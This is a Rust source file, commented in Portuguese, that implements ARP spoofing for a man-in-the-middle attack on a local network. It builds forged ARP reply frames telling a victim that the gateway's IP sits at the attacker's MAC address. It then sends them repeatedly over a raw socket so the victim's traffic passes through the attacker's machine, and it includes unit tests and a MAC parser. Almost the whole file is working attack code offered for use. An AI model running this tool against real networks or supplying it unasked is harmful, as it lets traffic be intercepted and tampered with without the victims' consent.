//! MITM por ARP spoofing: envia respostas ARP forjadas para uma vítima.
//!
//! O ARP não autentica: quem responde primeiro vence a cache. Enviando "o gateway está no
//! meu MAC" para a vítima, o tráfego dela passa por este computador. Exige root (raw socket)
//! e IP forwarding (`/proc/sys/net/ipv4/ip_forward=1`) para repassar.

use std::net::Ipv4Addr;
use std::time::Duration;

use pnet::datalink::{self, Channel};

/// Monta um frame Ethernet + ARP reply: "o `gateway_ip` está no `attacker_mac`",
/// endereçado à vítima (`target_mac`, `target_ip`).
pub fn build_arp_reply(
    attacker_mac: [u8; 6],
    gateway_ip: Ipv4Addr,
    target_mac: [u8; 6],
    target_ip: Ipv4Addr,
) -> [u8; 42] {
    let mut frame = [0u8; 42];
    frame[0..6].copy_from_slice(&target_mac); // Ethernet: destino = vítima
    frame[6..12].copy_from_slice(&attacker_mac); // origem = atacante
    frame[12..14].copy_from_slice(&[0x08, 0x06]); // EtherType ARP
    frame[14..16].copy_from_slice(&[0x00, 0x01]); // hardware type: Ethernet
    frame[16..18].copy_from_slice(&[0x08, 0x00]); // protocol type: IPv4
    frame[18] = 6; // hw addr len
    frame[19] = 4; // proto addr len
    frame[20..22].copy_from_slice(&[0x00, 0x02]); // operação: Reply
    frame[22..28].copy_from_slice(&attacker_mac); // sender MAC
    frame[28..32].copy_from_slice(&gateway_ip.octets()); // sender IP (o gateway forjado)
    frame[32..38].copy_from_slice(&target_mac); // target MAC
    frame[38..42].copy_from_slice(&target_ip.octets()); // target IP
    frame
}

/// Envia `count` respostas ARP forjadas para a vítima. Devolve quantas foram enviadas.
pub async fn arp_spoof(
    iface: &str,
    gateway_ip: Ipv4Addr,
    target_ip: Ipv4Addr,
    target_mac: [u8; 6],
    count: u32,
) -> Result<u32, String> {
    let interfaces = datalink::interfaces();
    let interface = interfaces.iter().find(|i| i.name == iface).ok_or_else(|| format!("interface {iface} não encontrada"))?;
    let mac = interface.mac.ok_or_else(|| "interface sem endereço MAC".to_string())?;

    let Ok(Channel::Ethernet(mut sender, _receiver)) = datalink::channel(interface, Default::default()) else {
        return Err("sem permissão para pacotes crus (root?)".into());
    };

    let frame = build_arp_reply(mac.octets(), gateway_ip, target_mac, target_ip);
    for _ in 0..count {
        let _ = sender.send_to(&frame, None);
        tokio::time::sleep(Duration::from_millis(500)).await;
    }
    Ok(count)
}

/// Converte `aa:bb:cc:00:00:01` (ou com hífen) em bytes.
pub fn parse_mac(value: &str) -> Option<[u8; 6]> {
    let clean = value.trim().replace('-', ":").to_lowercase();
    let parts: Vec<&str> = clean.split(':').collect();
    if parts.len() != 6 {
        return None;
    }
    let mut mac = [0u8; 6];
    for (i, part) in parts.iter().enumerate() {
        mac[i] = u8::from_str_radix(part, 16).ok()?;
    }
    Some(mac)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn builds_arp_reply() {
        let frame = build_arp_reply(
            [0xaa, 0xbb, 0xcc, 0x00, 0x00, 0x01],
            Ipv4Addr::new(192, 168, 18, 1),
            [0x00, 0x11, 0x22, 0x33, 0x44, 0x55],
            Ipv4Addr::new(192, 168, 18, 20),
        );
        assert_eq!(&frame[0..6], &[0x00, 0x11, 0x22, 0x33, 0x44, 0x55]); // destino = vítima
        assert_eq!(&frame[6..12], &[0xaa, 0xbb, 0xcc, 0x00, 0x00, 0x01]); // origem
        assert_eq!(&frame[12..14], &[0x08, 0x06]); // EtherType ARP
        assert_eq!(&frame[20..22], &[0x00, 0x02]); // operação Reply
        assert_eq!(&frame[28..32], &[192, 168, 18, 1]); // sender IP = gateway
        assert_eq!(&frame[38..42], &[192, 168, 18, 20]); // target IP = vítima
    }

    #[test]
    fn parses_mac() {
        assert_eq!(parse_mac("AA-BB-CC-00-00-01"), Some([0xaa, 0xbb, 0xcc, 0x00, 0x00, 0x01]));
        assert_eq!(parse_mac("aa:bb:cc"), None);
        assert_eq!(parse_mac("zz:bb:cc:00:00:01"), None);
    }
}
